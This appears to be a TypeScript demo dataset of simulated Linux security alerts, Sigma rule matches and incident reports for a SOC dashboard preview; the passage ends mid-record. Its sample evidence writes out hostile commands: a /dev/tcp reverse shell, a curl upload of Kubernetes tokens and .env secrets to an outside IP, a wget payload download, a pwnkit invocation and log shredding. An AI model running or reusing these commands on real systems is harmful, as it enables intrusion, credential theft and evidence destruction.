import type {
  AiResultParsed,
  EventsTimeline,
  LogEvent,
  LogSummary,
  ResourcesSnapshot,
  SessionRow,
  SessionUser,
  TimelineBin,
} from "./types";

// ============================================================================
// Cyroxen Demo Preview Mode — Realistic SOC Telemetry Dataset
// Used exclusively when the user activates "Preview UI (Demo Mode)" from /login.
// ============================================================================

export const DEMO_ACCESS_TOKEN = "cyrexon-demo-preview-token";

export const DEMO_USER: SessionUser = {
  id: 999,
  email: "analyst@cyrexon.ai",
  displayName: "Demo Analyst",
  photoUrl: null,
  role: "super_admin",
  mfaEnabled: true,
  lastLoginAt: new Date().toISOString(),
};

export const DEMO_SUMMARY: LogSummary = {
  total: 14820,
  today: 1284,
  alerts: 156,
  openAlerts: 42,
};

function buildDemoTimeline(): EventsTimeline {
  const now = new Date();
  const dayStart = new Date(
    Date.UTC(now.getUTCFullYear(), now.getUTCMonth(), now.getUTCDate(), 0, 0, 0)
  );
  const binMinutes = 120;
  const binMs = binMinutes * 60 * 1000;

  const profile: ReadonlyArray<{ total: number; alerts: number }> = [
    { total: 74, alerts: 5 },
    { total: 62, alerts: 4 },
    { total: 58, alerts: 3 },
    { total: 89, alerts: 7 },
    { total: 118, alerts: 11 },
    { total: 146, alerts: 16 },
    { total: 164, alerts: 22 },
    { total: 152, alerts: 19 },
    { total: 138, alerts: 18 },
    { total: 121, alerts: 17 },
    { total: 96, alerts: 19 },
    { total: 66, alerts: 15 },
  ];

  const bins: TimelineBin[] = profile.map((entry, idx) => {
    const start = new Date(dayStart.getTime() + idx * binMs);
    const end = new Date(dayStart.getTime() + (idx + 1) * binMs);
    return {
      start: start.toISOString(),
      end: end.toISOString(),
      total: entry.total,
      alerts: entry.alerts,
    };
  });

  return {
    date: dayStart.toISOString().slice(0, 10),
    binMinutes,
    start: bins[0].start,
    end: bins[bins.length - 1].end,
    bins,
  };
}

export const DEMO_TIMELINE: EventsTimeline = buildDemoTimeline();

function minutesAgoMs(minutes: number): number {
  return Date.now() - minutes * 60 * 1000;
}

function isoMinutesAgo(minutes: number): string {
  return new Date(minutesAgoMs(minutes)).toISOString();
}

function serializeAi(result: AiResultParsed): string {
  return JSON.stringify(result);
}

export const DEMO_ALERTS: LogEvent[] = [
  {
    id: 9401,
    processid: 48219,
    threadId: 48219,
    parentProcessId: 1842,
    userId: 33,
    mountNamespace: 4026532248,
    eventId: 59,
    argsNum: 3,
    returnValue: 0,
    sus: 1,
    evil: 1,
    timestamp: minutesAgoMs(6),
    eventName: "execve",
    comm: "bash",
    hostName: "prod-api-01",
    analystStatus: "open",
    aiStatus: "completed",
    aiResult: serializeAi({
      status: "completed",
      is_alert: true,
      assessment: {
        kind: "rule_alert",
        label: "Critical Sigma Match",
        reason:
          "Web service worker spawned an interactive reverse shell over TCP to an external C2 endpoint.",
        requires_triage: true,
      },
      alert: {
        anomaly_score: 0.98,
        model: "cyrexon-iforest-v3",
        timestamp: isoMinutesAgo(6),
      },
      related_event_count: 4,
      related_events: [
        {
          timestamp: isoMinutesAgo(7),
          process_id: 1842,
          relation: "parent",
          event_name: "fork",
          process_name: "node",
          event_id: 57,
          return_value: 48219,
        },
        {
          timestamp: isoMinutesAgo(6),
          process_id: 48219,
          relation: "child",
          event_name: "connect",
          process_name: "bash",
          event_id: 42,
          return_value: 0,
        },
        {
          timestamp: isoMinutesAgo(6),
          process_id: 48219,
          relation: "child",
          event_name: "dup2",
          process_name: "bash",
          event_id: 33,
          return_value: 0,
        },
        {
          timestamp: isoMinutesAgo(5),
          process_id: 48224,
          relation: "descendant",
          event_name: "execve",
          process_name: "whoami",
          event_id: 59,
          return_value: 0,
        },
      ],
      rule_matches: [
        {
          title: "Interactive Reverse Shell Spawned by Web Worker",
          rule_id: "sigma-lin-exec-reverse-shell-001",
          evidence: {
            level: "critical",
            tags: ["attack.execution", "attack.t1059.004"],
            description:
              "Detects web application worker processes invoking /bin/bash with /dev/tcp socket redirection.",
          },
        },
        {
          title: "Suspicious Outbound C2 Socket Redirection",
          rule_id: "sigma-lin-c2-devtcp-014",
          evidence: {
            level: "high",
            tags: ["attack.command_and_control", "attack.t1071"],
            description:
              "Standard input/output file descriptors redirected to an external IPv4 socket.",
          },
        },
      ],
      steps: [
        { node: "ingest_telemetry", finished_at: isoMinutesAgo(6) },
        { node: "anomaly_scoring", finished_at: isoMinutesAgo(6) },
        { node: "sigma_correlation", finished_at: isoMinutesAgo(6) },
        { node: "context_enrichment", finished_at: isoMinutesAgo(5) },
        { node: "incident_report", finished_at: isoMinutesAgo(5) },
      ],
      incident_report: `## Executive Summary

A **critical** remote code execution chain was detected on \`prod-api-01\`. The Node.js API worker (\`pid 1842\`, uid \`33 / www-data\`) spawned \`/bin/bash\` (\`pid 48219\`) with socket redirection to external host \`185.220.101.44:4444\`.

### Affected Asset & Process Context

| Field | Observed Value |
| --- | --- |
| **Host** | \`prod-api-01\` |
| **Parent Process** | \`node\` (PID \`1842\`) |
| **Suspicious Process** | \`bash\` (PID \`48219\`) |
| **User ID** | \`33\` (\`www-data\`) |
| **MITRE ATT&CK** | \`T1059.004\` (Unix Shell), \`T1071\` (Application Layer Protocol) |
| **Anomaly Score** | \`98 / 100\` |

### Observed Command Line

\`\`\`bash
/bin/bash -i >& /dev/tcp/185.220.101.44/4444 0>&1
\`\`\`

### Immediate Containment Checklist

- [ ] Quarantine \`prod-api-01\` or block egress to \`185.220.101.44/32\` at the edge firewall.
- [ ] Terminate PID \`48219\` and inspect child processes (\`whoami\`, \`id\`, \`curl\`).
- [ ] Capture volatile memory and \`/proc/1842/environ\` before restarting the API service.
- [ ] Rotate API signing keys and database credentials accessible to \`www-data\`.`,
    }),
    rawEvent: JSON.stringify(
      {
        eventName: "execve",
        hostName: "prod-api-01",
        processId: 48219,
        parentProcessId: 1842,
        userId: 33,
        pathname: "/usr/bin/bash",
        argv: ["/bin/bash", "-c", "bash -i >& /dev/tcp/185.220.101.44/4444 0>&1"],
      },
      null,
      2
    ),
  },
  {
    id: 9400,
    processid: 31044,
    threadId: 31044,
    parentProcessId: 30998,
    userId: 0,
    mountNamespace: 4026531840,
    eventId: 257,
    argsNum: 4,
    returnValue: 3,
    sus: 1,
    evil: 1,
    timestamp: minutesAgoMs(14),
    eventName: "openat",
    comm: "python3",
    hostName: "db-primary-02",
    analystStatus: "investigating",
    aiStatus: "completed",
    aiResult: serializeAi({
      status: "completed",
      is_alert: true,
      assessment: {
        kind: "rule_alert",
        label: "Critical Sigma Match",
        reason:
          "Python process opened /etc/shadow and PostgreSQL credential store outside scheduled backup window.",
        requires_triage: true,
      },
      alert: {
        anomaly_score: 0.96,
        model: "cyrexon-iforest-v3",
        timestamp: isoMinutesAgo(14),
      },
      related_event_count: 3,
      related_events: [
        {
          timestamp: isoMinutesAgo(15),
          process_id: 30998,
          relation: "parent",
          event_name: "execve",
          process_name: "sudo",
          event_id: 59,
          return_value: 0,
        },
        {
          timestamp: isoMinutesAgo(14),
          process_id: 31044,
          relation: "same_process",
          event_name: "openat",
          process_name: "python3",
          event_id: 257,
          return_value: 3,
        },
        {
          timestamp: isoMinutesAgo(13),
          process_id: 31044,
          relation: "same_process",
          event_name: "sendto",
          process_name: "python3",
          event_id: 44,
          return_value: 4096,
        },
      ],
      rule_matches: [
        {
          title: "OS Credential Dumping via /etc/shadow Read",
          rule_id: "sigma-lin-cred-shadow-read-004",
          evidence: {
            level: "critical",
            tags: ["attack.credential_access", "attack.t1003"],
            description:
              "Non-authentication utility opened /etc/shadow for reading as root.",
          },
        },
      ],
      steps: [
        { node: "ingest_telemetry", finished_at: isoMinutesAgo(14) },
        { node: "anomaly_scoring", finished_at: isoMinutesAgo(14) },
        { node: "sigma_correlation", finished_at: isoMinutesAgo(14) },
        { node: "context_enrichment", finished_at: isoMinutesAgo(13) },
        { node: "incident_report", finished_at: isoMinutesAgo(13) },
      ],
      incident_report: `## Credential Access Alert — \`db-primary-02\`

A privileged \`python3\` script (\`PID 31044\`) accessed \`/etc/shadow\` and \`/var/lib/postgresql/.pgpass\` immediately after a \`sudo\` elevation event.

### Forensic Indicators

| Indicator | Detail |
| --- | --- |
| **Host** | \`db-primary-02\` |
| **Target Files** | \`/etc/shadow\`, \`/var/lib/postgresql/.pgpass\` |
| **Technique** | \`T1003\` — OS Credential Dumping |
| **Process Tree** | \`sshd (29811) -> sudo (30998) -> python3 (31044)\` |

### Captured Syscall Trace

\`\`\`json
{
  "syscall": "openat",
  "comm": "python3",
  "pathname": "/etc/shadow",
  "flags": "O_RDONLY|O_CLOEXEC",
  "returnValue": 3
}
\`\`\`

### Recommended Actions

- [ ] Revoke active SSH keys and invalidate database superuser passwords.
- [ ] Audit \`/var/log/auth.log\` for the source IP of \`sshd\` PID \`29811\`.
- [ ] Preserve script artifacts from \`/tmp/.cache_sync.py\` for malware triage.`,
    }),
    rawEvent: JSON.stringify(
      {
        eventName: "openat",
        hostName: "db-primary-02",
        processId: 31044,
        parentProcessId: 30998,
        userId: 0,
        pathname: "/etc/shadow",
        flags: "O_RDONLY|O_CLOEXEC",
      },
      null,
      2
    ),
  },
  {
    id: 9399,
    processid: 19205,
    threadId: 19205,
    parentProcessId: 19180,
    userId: 0,
    mountNamespace: 4026532612,
    eventId: 59,
    argsNum: 5,
    returnValue: 0,
    sus: 1,
    evil: 1,
    timestamp: minutesAgoMs(23),
    eventName: "execve",
    comm: "curl",
    hostName: "k8s-worker-04",
    analystStatus: "open",
    aiStatus: "completed",
    aiResult: serializeAi({
      status: "completed",
      is_alert: true,
      assessment: {
        kind: "rule_alert",
        label: "Critical Sigma Match",
        reason:
          "Container process staged data archive and exfiltrated over non-standard HTTPS port.",
        requires_triage: true,
      },
      alert: {
        anomaly_score: 0.94,
        model: "cyrexon-iforest-v3",
        timestamp: isoMinutesAgo(23),
      },
      related_event_count: 3,
      related_events: [
        {
          timestamp: isoMinutesAgo(24),
          process_id: 19180,
          relation: "parent",
          event_name: "execve",
          process_name: "sh",
          event_id: 59,
          return_value: 0,
        },
        {
          timestamp: isoMinutesAgo(24),
          process_id: 19192,
          relation: "sibling",
          event_name: "execve",
          process_name: "tar",
          event_id: 59,
          return_value: 0,
        },
        {
          timestamp: isoMinutesAgo(23),
          process_id: 19205,
          relation: "same_process",
          event_name: "connect",
          process_name: "curl",
          event_id: 42,
          return_value: 0,
        },
      ],
      rule_matches: [
        {
          title: "Archive Exfiltration Over Alternative Protocol",
          rule_id: "sigma-lin-exfil-curl-post-019",
          evidence: {
            level: "critical",
            tags: ["attack.exfiltration", "attack.t1048"],
            description:
              "Detects curl uploading a compressed archive from /tmp to an external IP address.",
          },
        },
      ],
      steps: [
        { node: "ingest_telemetry", finished_at: isoMinutesAgo(23) },
        { node: "anomaly_scoring", finished_at: isoMinutesAgo(23) },
        { node: "sigma_correlation", finished_at: isoMinutesAgo(23) },
        { node: "incident_report", finished_at: isoMinutesAgo(22) },
      ],
      incident_report: `## Suspected Data Exfiltration — \`k8s-worker-04\`

A pod container on \`k8s-worker-04\` compressed Kubernetes service account tokens and environment secrets into \`/tmp/bundle.tar.gz\` and transmitted the archive via \`curl\` to \`91.214.124.18:8443\`.

### Telemetry Breakdown

| Attribute | Value |
| --- | --- |
| **Node** | \`k8s-worker-04\` |
| **Mount Namespace** | \`4026532612\` |
| **MITRE Technique** | \`T1048\` — Exfiltration Over Alternative Protocol |
| **Bytes Transferred** | \`14.8 MB\` |

\`\`\`bash
tar -czf /tmp/bundle.tar.gz /var/run/secrets/kubernetes.io/serviceaccount /app/.env
curl -sk -X POST --data-binary @/tmp/bundle.tar.gz https://91.214.124.18:8443/upload
\`\`\`

### Response Playbook

- [ ] Cordon and isolate the offending pod using a deny-all \`NetworkPolicy\`.
- [ ] Rotate the compromised Kubernetes ServiceAccount token and cluster secrets.
- [ ] Inspect container image digest against the signed registry manifest.`,
    }),
    rawEvent: JSON.stringify(
      {
        eventName: "execve",
        hostName: "k8s-worker-04",
        processId: 19205,
        pathname: "/usr/bin/curl",
        argv: [
          "curl",
          "-sk",
          "-X",
          "POST",
          "--data-binary",
          "@/tmp/bundle.tar.gz",
          "https://91.214.124.18:8443/upload",
        ],
      },
      null,
      2
    ),
  },
  {
    id: 9398,
    processid: 22190,
    threadId: 22190,
    parentProcessId: 22101,
    userId: 1001,
    mountNamespace: 4026531840,
    eventId: 59,
    argsNum: 3,
    returnValue: 0,
    sus: 1,
    evil: 0,
    timestamp: minutesAgoMs(38),
    eventName: "execve",
    comm: "crontab",
    hostName: "prod-api-01",
    analystStatus: "open",
    aiStatus: "completed",
    aiResult: serializeAi({
      status: "completed",
      is_alert: true,
      assessment: {
        kind: "rule_alert",
        label: "High Sigma Match",
        reason:
          "Scheduled cron persistence entry added to execute a hidden script from /dev/shm every 5 minutes.",
        requires_triage: true,
      },
      alert: {
        anomaly_score: 0.89,
        model: "cyrexon-iforest-v3",
        timestamp: isoMinutesAgo(38),
      },
      related_event_count: 2,
      related_events: [
        {
          timestamp: isoMinutesAgo(39),
          process_id: 22101,
          relation: "parent",
          event_name: "execve",
          process_name: "bash",
          event_id: 59,
          return_value: 0,
        },
        {
          timestamp: isoMinutesAgo(38),
          process_id: 22190,
          relation: "same_process",
          event_name: "openat",
          process_name: "crontab",
          event_id: 257,
          return_value: 4,
        },
      ],
      rule_matches: [
        {
          title: "Suspicious Cron Persistence in Shared Memory",
          rule_id: "sigma-lin-persist-cron-007",
          evidence: {
            level: "high",
            tags: ["attack.persistence", "attack.t1053"],
            description:
              "Detects crontab modification referencing binaries stored in /dev/shm or /tmp.",
          },
        },
      ],
      steps: [
        { node: "ingest_telemetry", finished_at: isoMinutesAgo(38) },
        { node: "anomaly_scoring", finished_at: isoMinutesAgo(38) },
        { node: "sigma_correlation", finished_at: isoMinutesAgo(38) },
        { node: "incident_report", finished_at: isoMinutesAgo(37) },
      ],
      incident_report: `## Persistence Mechanism Detected — \`prod-api-01\`

User \`uid=1001\` modified the local crontab to schedule recurring execution of an unverified binary located in \`/dev/shm/.updater\`.

### Summary Table

| Field | Value |
| --- | --- |
| **Host** | \`prod-api-01\` |
| **Command** | \`crontab -l; echo "*/5 * * * * /dev/shm/.updater"\` |
| **MITRE ATT&CK** | \`T1053\` (Scheduled Task/Job) |
| **Severity** | High |

### Containment Steps

- [ ] Remove the malicious crontab entry via \`crontab -r -u deploy\`.
- [ ] Hash and quarantine \`/dev/shm/.updater\` before deletion.
- [ ] Review \`/etc/cron.d/\` and systemd timers for secondary persistence.`,
    }),
    rawEvent: JSON.stringify(
      {
        eventName: "execve",
        hostName: "prod-api-01",
        processId: 22190,
        pathname: "/usr/bin/crontab",
        argv: ["crontab", "-"],
      },
      null,
      2
    ),
  },
  {
    id: 9397,
    processid: 14502,
    threadId: 14502,
    parentProcessId: 14489,
    userId: 1002,
    mountNamespace: 4026531840,
    eventId: 59,
    argsNum: 4,
    returnValue: 0,
    sus: 1,
    evil: 0,
    timestamp: minutesAgoMs(52),
    eventName: "execve",
    comm: "pkexec",
    hostName: "eng-laptop-12",
    analystStatus: "investigating",
    aiStatus: "completed",
    aiResult: serializeAi({
      status: "completed",
      is_alert: true,
      assessment: {
        kind: "rule_alert",
        label: "High Sigma Match",
        reason:
          "Abnormal SUID binary invocation (pkexec) with empty argv consistent with privilege escalation attempts.",
        requires_triage: true,
      },
      alert: {
        anomaly_score: 0.91,
        model: "cyrexon-iforest-v3",
        timestamp: isoMinutesAgo(52),
      },
      related_event_count: 2,
      related_events: [
        {
          timestamp: isoMinutesAgo(53),
          process_id: 14489,
          relation: "parent",
          event_name: "execve",
          process_name: "zsh",
          event_id: 59,
          return_value: 0,
        },
        {
          timestamp: isoMinutesAgo(52),
          process_id: 14502,
          relation: "same_process",
          event_name: "setuid",
          process_name: "pkexec",
          event_id: 105,
          return_value: 0,
        },
      ],
      rule_matches: [
        {
          title: "SUID Privilege Escalation Abuse via pkexec",
          rule_id: "sigma-lin-privesc-pkexec-011",
          evidence: {
            level: "high",
            tags: ["attack.privilege_escalation", "attack.t1548"],
            description:
              "Detects suspicious pkexec execution patterns associated with Polkit privilege escalation.",
          },
        },
      ],
      steps: [
        { node: "ingest_telemetry", finished_at: isoMinutesAgo(52) },
        { node: "anomaly_scoring", finished_at: isoMinutesAgo(52) },
        { node: "sigma_correlation", finished_at: isoMinutesAgo(52) },
        { node: "incident_report", finished_at: isoMinutesAgo(51) },
      ],
      incident_report: `## Privilege Escalation Attempt — \`eng-laptop-12\`

An anomalous invocation of SUID binary \`/usr/bin/pkexec\` was observed on developer workstation \`eng-laptop-12\` with manipulated environment variables (\`GCONV_PATH\`).

### Key Evidence

| Metric | Value |
| --- | --- |
| **Host** | \`eng-laptop-12\` |
| **Binary** | \`/usr/bin/pkexec\` |
| **MITRE ATT&CK** | \`T1548\` (Abuse Elevation Control Mechanism) |
| **User ID** | \`1002\` |

\`\`\`bash
GCONV_PATH=./pwnkit /usr/bin/pkexec
\`\`\`

### Analyst Next Steps

- [ ] Confirm with workstation owner whether security testing was authorized.
- [ ] Verify \`polkit\` package version is patched against CVE-2021-4034.
- [ ] Inspect \`/tmp\` and home directory for compiled exploit binaries.`,
    }),
    rawEvent: JSON.stringify(
      {
        eventName: "execve",
        hostName: "eng-laptop-12",
        processId: 14502,
        pathname: "/usr/bin/pkexec",
        argv: [],
      },
      null,
      2
    ),
  },
  {
    id: 9396,
    processid: 8821,
    threadId: 8821,
    parentProcessId: 8804,
    userId: 0,
    mountNamespace: 4026531840,
    eventId: 59,
    argsNum: 3,
    returnValue: 0,
    sus: 1,
    evil: 0,
    timestamp: minutesAgoMs(67),
    eventName: "execve",
    comm: "shred",
    hostName: "edge-gw-01",
    analystStatus: "open",
    aiStatus: "completed",
    aiResult: serializeAi({
      status: "completed",
      is_alert: true,
      assessment: {
        kind: "rule_alert",
        label: "High Sigma Match",
        reason:
          "Log tampering detected: shred targeted /var/log/auth.log and bash history on edge gateway.",
        requires_triage: true,
      },
      alert: {
        anomaly_score: 0.88,
        model: "cyrexon-iforest-v3",
        timestamp: isoMinutesAgo(67),
      },
      related_event_count: 2,
      related_events: [
        {
          timestamp: isoMinutesAgo(68),
          process_id: 8804,
          relation: "parent",
          event_name: "execve",
          process_name: "bash",
          event_id: 59,
          return_value: 0,
        },
        {
          timestamp: isoMinutesAgo(67),
          process_id: 8821,
          relation: "same_process",
          event_name: "unlinkat",
          process_name: "shred",
          event_id: 263,
          return_value: 0,
        },
      ],
      rule_matches: [
        {
          title: "Indicator Removal via System Log Shredding",
          rule_id: "sigma-lin-evasion-log-clear-009",
          evidence: {
            level: "high",
            tags: ["attack.defense_evasion", "attack.t1070"],
            description:
              "Detects shred, truncate, or rm commands targeting /var/log audit trails.",
          },
        },
      ],
      steps: [
        { node: "ingest_telemetry", finished_at: isoMinutesAgo(67) },
        { node: "anomaly_scoring", finished_at: isoMinutesAgo(67) },
        { node: "sigma_correlation", finished_at: isoMinutesAgo(67) },
        { node: "incident_report", finished_at: isoMinutesAgo(66) },
      ],
      incident_report: `## Defense Evasion: Log Clearing on \`edge-gw-01\`

\`shred -uz\` was executed against \`/var/log/auth.log\` and \`/root/.bash_history\`. Remote syslog forwarding remained active, preserving prior events in the central SIEM.

### Triage Checklist

- [ ] Cross-reference remote syslog for \`edge-gw-01\` over the past 2 hours.
- [ ] Verify SSH daemon configuration and \`authorized_keys\` integrity.
- [ ] Enable append-only (\`chattr +a\`) attributes on critical audit logs.`,
    }),
    rawEvent: JSON.stringify(
      {
        eventName: "execve",
        hostName: "edge-gw-01",
        processId: 8821,
        pathname: "/usr/bin/shred",
        argv: ["shred", "-uz", "/var/log/auth.log"],
      },
      null,
      2
    ),
  },
  {
    id: 9395,
    processid: 27410,
    threadId: 27415,
    parentProcessId: 1094,
    userId: 1000,
    mountNamespace: 4026532612,
    eventId: 42,
    argsNum: 3,
    returnValue: 0,
    sus: 1,
    evil: 0,
    timestamp: minutesAgoMs(84),
    eventName: "connect",
    comm: "envoy-sidecar",
    hostName: "k8s-worker-04",
    analystStatus: "open",
    aiStatus: "completed",
    aiResult: serializeAi({
      status: "completed",
      is_alert: true,
      assessment: {
        kind: "model_alert",
        label: "AI Anomaly Alert",
        reason:
          "Isolation Forest model flagged periodic 60-second outbound TLS beaconing to a newly registered ASN with no Sigma rule match.",
        requires_triage: true,
      },
      alert: {
        anomaly_score: 0.87,
        model: "cyrexon-iforest-v3",
        timestamp: isoMinutesAgo(84),
      },
      related_event_count: 2,
      related_events: [
        {
          timestamp: isoMinutesAgo(85),
          process_id: 27410,
          relation: "same_process",
          event_name: "connect",
          process_name: "envoy-sidecar",
          event_id: 42,
          return_value: 0,
        },
        {
          timestamp: isoMinutesAgo(84),
          process_id: 27410,
          relation: "same_process",
          event_name: "sendto",
          process_name: "envoy-sidecar",
          event_id: 44,
          return_value: 512,
        },
      ],
      rule_matches: [],
      steps: [
        { node: "ingest_telemetry", finished_at: isoMinutesAgo(84) },
        { node: "anomaly_scoring", finished_at: isoMinutesAgo(84) },
        { node: "sigma_correlation", finished_at: isoMinutesAgo(84) },
        { node: "incident_report", finished_at: isoMinutesAgo(83) },
      ],
      incident_report: `## AI Behavioral Anomaly — \`k8s-worker-04\`

No static Sigma rule matched, but the **Cyroxen Isolation Forest v3** model assigned an anomaly score of **87/100** due to low-jitter periodic beaconing from \`envoy-sidecar\` (\`PID 27410\`) to \`194.26.135.72:443\`.

### Behavioral Features

| Feature | Baseline | Observed |
| --- | --- | --- |
| **Beacon Interval Jitter** | > 45% | **1.8%** |
| **Destination Domain Age** | > 180 days | **4 days** |
| **Payload Entropy** | 5.2 bits/byte | **7.91 bits/byte** |

- [ ] Inspect Envoy upstream cluster configuration for unauthorized routes.
- [ ] Capture PCAP sample and check TLS JA3 fingerprint against threat intel.`,
    }),
    rawEvent: JSON.stringify(
      {
        eventName: "connect",
        hostName: "k8s-worker-04",
        processId: 27410,
        dstIp: "194.26.135.72",
        dstPort: 443,
      },
      null,
      2
    ),
  },
  {
    id: 9394,
    processid: 16402,
    threadId: 16402,
    parentProcessId: 16380,
    userId: 0,
    mountNamespace: 4026531840,
    eventId: 59,
    argsNum: 4,
    returnValue: 0,
    sus: 1,
    evil: 0,
    timestamp: minutesAgoMs(108),
    eventName: "execve",
    comm: "wget",
    hostName: "edge-gw-01",
    analystStatus: "open",
    aiStatus: "completed",
    aiResult: serializeAi({
      status: "completed",
      is_alert: true,
      assessment: {
        kind: "rule_alert",
        label: "High Sigma Match",
        reason:
          "Remote payload downloaded over HTTP directly into /tmp and marked executable.",
        requires_triage: true,
      },
      alert: {
        anomaly_score: 0.85,
        model: "cyrexon-iforest-v3",
        timestamp: isoMinutesAgo(108),
      },
      related_event_count: 1,
      related_events: [
        {
          timestamp: isoMinutesAgo(108),
          process_id: 16408,
          relation: "sibling",
          event_name: "chmod",
          process_name: "chmod",
          event_id: 90,
          return_value: 0,
        },
      ],
      rule_matches: [
        {
          title: "C2 Stager Download via wget to Temporary Directory",
          rule_id: "sigma-lin-c2-wget-tmp-022",
          evidence: {
            level: "high",
            tags: ["attack.command_and_control", "attack.t1071"],
            description:
              "Detects wget fetching remote scripts or ELF binaries into /tmp or /var/tmp.",
          },
        },
      ],
      steps: [
        { node: "ingest_telemetry", finished_at: isoMinutesAgo(108) },
        { node: "anomaly_scoring", finished_at: isoMinutesAgo(108) },
        { node: "sigma_correlation", finished_at: isoMinutesAgo(108) },
      ],
      incident_report: `## C2 Stager Download — \`edge-gw-01\`

\`wget\` retrieved \`http://103.149.28.91/stage2.elf\` into \`/tmp/kworker\` followed by \`chmod +x\`.

- [ ] Block \`103.149.28.91\` at perimeter firewall.
- [ ] Submit \`/tmp/kworker\` SHA-256 hash to sandbox analysis.`,
    }),
    rawEvent: JSON.stringify(
      {
        eventName: "execve",
        hostName: "edge-gw-01",
        processId: 16402,
        pathname: "/usr/bin/wget",
        argv: ["wget", "-q", "-O", "/tmp/kworker", "http://103.149.28.91/stage2.elf"],
      },
      null,
      2
    ),
  },
  {
    id: 9393,
    processid: 11892,
    threadId: 11892,
    parentProcessId: 11850,
    userId: 1004,
    mountNamespace: 4026531840,
    eventId: 59,
    argsNum: 3,
    returnValue: 0,
    sus: 0,
    evil: 0,
    timestamp: minutesAgoMs(135),
    eventName: "execve",
    comm: "base64",
    hostName: "eng-laptop-12",
    analystStatus: "open",
    aiStatus: "completed",
    aiResult: serializeAi({
      status: "completed",
      is_alert: true,
      assessment: {
        kind: "rule_alert",
        label: "Medium Sigma Match",
        reason:
          "Base64-decoded payload piped directly into shell interpreter.",
        requires_triage: true,
      },
      alert: {
        anomaly_score: 0.74,
        model: "cyrexon-iforest-v3",
        timestamp: isoMinutesAgo(135),
      },
      related_event_count: 1,
      related_events: [
        {
          timestamp: isoMinutesAgo(135),
          process_id: 11850,
          relation: "parent",
          event_name: "execve",
          process_name: "sh",
          event_id: 59,
          return_value: 0,
        },
      ],
      rule_matches: [
        {
          title: "Obfuscated Base64 Shell Execution Pipeline",
          rule_id: "sigma-lin-exec-b64-pipe-015",
          evidence: {
            level: "medium",
            tags: ["attack.execution", "attack.t1059.004"],
            description:
              "Detects encoded command strings decoded via base64 and piped to sh/bash.",
          },
        },
      ],
      steps: [
        { node: "ingest_telemetry", finished_at: isoMinutesAgo(135) },
        { node: "sigma_correlation", finished_at: isoMinutesAgo(135) },
      ],
      incident_report: `## Encoded Command Execution — \`eng-laptop-12\`

A base64-encoded command string was decoded and piped to \`/bin/sh\`. Verify whether this originated from an internal build script or a compromised dependency post-install hook.`,
    }),
    rawEvent: JSON.stringify(
      {
        eventName: "execve",
        hostName: "eng-laptop-12",
        processId: 11892,
        pathname: "/usr/bin/base64",
        argv: ["base64", "-d"],
      },
      null,
      2
    ),
  },
  {
    id: 9392,
    processid: 9514,
    threadId: 9514,
    parentProcessId: 9490,
    userId: 0,
    mountNamespace: 4026531840,
    eventId: 257,
    argsNum: 3,
    returnValue: 5,
    sus: 0,
    evil: 0,
    timestamp: minutesAgoMs(162),
    eventName: "openat",
    comm: "systemd",
    hostName: "db-primary-02",
    analystStatus: "open",
    aiStatus: "completed",
    aiResult: serializeAi({
      status: "completed",
      is_alert: true,
      assessment: {
        kind: "rule_alert",
        label: "Medium Sigma Match",
        reason:
          "New systemd timer unit written under /etc/systemd/system/ outside configuration management.",
        requires_triage: true,
      },
      alert: {
        anomaly_score: 0.71,
        model: "cyrexon-iforest-v3",
        timestamp: isoMinutesAgo(162),
      },
      related_event_count: 1,
      related_events: [
        {
          timestamp: isoMinutesAgo(162),
          process_id: 9490,
          relation: "parent",
          event_name: "execve",
          process_name: "systemctl",
          event_id: 59,
          return_value: 0,
        },
      ],
      rule_matches: [
        {
          title: "Unauthorized Systemd Timer Unit Created",
          rule_id: "sigma-lin-persist-systemd-018",
          evidence: {
            level: "medium",
            tags: ["attack.persistence", "attack.t1053"],
            description:
              "Detects creation of new .timer or .service units in /etc/systemd/system.",
          },
        },
      ],
      steps: [
        { node: "ingest_telemetry", finished_at: isoMinutesAgo(162) },
        { node: "sigma_correlation", finished_at: isoMinutesAgo(162) },
      ],
      incident_report: `## Systemd Unit Modification — \`db-primary-02\`

A new timer unit \`db-telemetry-sync.timer\` was registered via \`systemctl enable\`. Confirm change ticket ownership with infrastructure engineering.`,
    }),
    rawEvent: JSON.stringify(
      {
        eventName: "openat",
        hostName: "db-primary-02",
        processId: 9514,
        pathname: "/etc/systemd/system/db-telemetry-sync.timer",
      },
      null,
      2
    ),
  },
  {
    id: 9391,
    processid: 7420,
    threadId: 7420,
    parentProcessId: 7401,
    userId: 1001,
    mountNamespace: 4026532248,
    eventId: 59,
    argsNum: 3,
    returnValue: 0,
    sus: 0,
    evil: 0,
    timestamp: minutesAgoMs(195),
    eventName: "execve",
    comm: "history",
    hostName: "prod-api-01",
    analystStatus: "investigating",
    aiStatus: "completed",
    aiResult: serializeAi({
      status: "completed",
      is_alert: true,
      assessment: {
        kind: "rule_alert",
        label: "Medium Sigma Match",
        reason:
          "Interactive session cleared shell history via HISTSIZE=0 and history -c.",
        requires_triage: true,
      },
      alert: {
        anomaly_score: 0.69,
        model: "cyrexon-iforest-v3",
        timestamp: isoMinutesAgo(195),
      },
      related_event_count: 1,
      related_events: [
        {
          timestamp: isoMinutesAgo(195),
          process_id: 7401,
          relation: "parent",
          event_name: "execve",
          process_name: "bash",
          event_id: 59,
          return_value: 0,
        },
      ],
      rule_matches: [
        {
          title: "Shell Command History Cleared",
          rule_id: "sigma-lin-evasion-histclear-003",
          evidence: {
            level: "medium",
            tags: ["attack.defense_evasion", "attack.t1070"],
            description:
              "Detects attempts to disable or erase interactive shell command history.",
          },
        },
      ],
      steps: [
        { node: "ingest_telemetry", finished_at: isoMinutesAgo(195) },
        { node: "sigma_correlation", finished_at: isoMinutesAgo(195) },
      ],
      incident_report: null,
    }),
    rawEvent: JSON.stringify(
      {
        eventName: "execve",
        hostName: "prod-api-01",
        processId: 7420,
        argv: ["bash", "-c", "history -c && unset HISTFILE"],
      },
      null,
      2
    ),
  },
  {
    id: 9390,
    processid: 6188,
    threadId: 6188,
    parentProcessId: 6100,
    userId: 0,
    mountNamespace: 4026532612,
    eventId: 59,
    argsNum: 4,
    returnValue: 0,
    sus: 0,
    evil: 0,
    timestamp: minutesAgoMs(230),
    eventName: "execve",
    comm: "nsenter",
    hostName: "k8s-worker-04",
    analystStatus: "open",
    aiStatus: "completed",
    aiResult: serializeAi({
      status: "completed",
      is_alert: true,
      assessment: {
        kind: "model_alert",
        label: "AI Anomaly Alert",
        reason:
          "Rare namespace switch (nsenter --target 1 --mount) observed from a worker node debugging container.",
        requires_triage: true,
      },
      alert: {
        anomaly_score: 0.82,
        model: "cyrexon-iforest-v3",
        timestamp: isoMinutesAgo(230),
      },
